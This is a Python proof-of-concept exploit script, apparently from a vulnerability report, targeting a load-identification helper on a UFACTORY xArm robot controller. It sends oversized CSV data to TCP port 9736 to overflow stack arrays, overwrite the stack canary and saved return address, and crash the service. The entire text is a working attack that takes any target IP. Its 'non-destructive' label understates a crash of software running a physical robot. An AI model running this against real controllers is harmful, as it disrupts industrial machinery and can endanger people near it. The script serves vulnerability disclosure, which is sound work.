#!/usr/bin/env python3
"""XARMCTRL-F2 reproduction.

UFACTORY xArm controller runtime 2.8.2 ships LoadIdenServer, the helper that the
controller starts for a load-identification request.  The helper listens on TCP
9736, stores the received bytes as a CSV data set and then parses every line in
friction_identify(), indexing four 840000-byte stack arrays with
record_index*7 + (field_index-1) and no bound on the record count.

This script sends 15002 records of 29 comma-separated values.  The last records
write past the arrays into the stack canary and the saved return address, so the
helper aborts with "stack smashing detected" (SIGABRT).  Sending 15010 records
instead corrupts the saved return address and produces a SIGSEGV.

Usage:
    python3 poc.py <controller-ip> [record-count]

The request is non-destructive: it only provides a training data set to the
identification service, which exits after handling one client.
"""

import socket
import sys

PORT = 9736
FIELDS = 29
DEFAULT_RECORDS = 15002


def main():
    if len(sys.argv) not in (2, 3):
        print(__doc__)
        return 1
    host = sys.argv[1]
    records = int(sys.argv[2]) if len(sys.argv) == 3 else DEFAULT_RECORDS
    line = (",".join(["1"] * FIELDS) + "\r\r\n").encode()
    sock = socket.create_connection((host, PORT), timeout=10)
    sock.sendall(line * records)
    sock.shutdown(socket.SHUT_WR)
    sock.close()
    print("[+] tcp/%d: %d records x %d fields sent" % (PORT, records, FIELDS))
    print("[*] the identification helper aborts with "
          "'*** stack smashing detected ***' (SIGABRT) when it parses the data")
    return 0


if __name__ == "__main__":
    sys.exit(main())
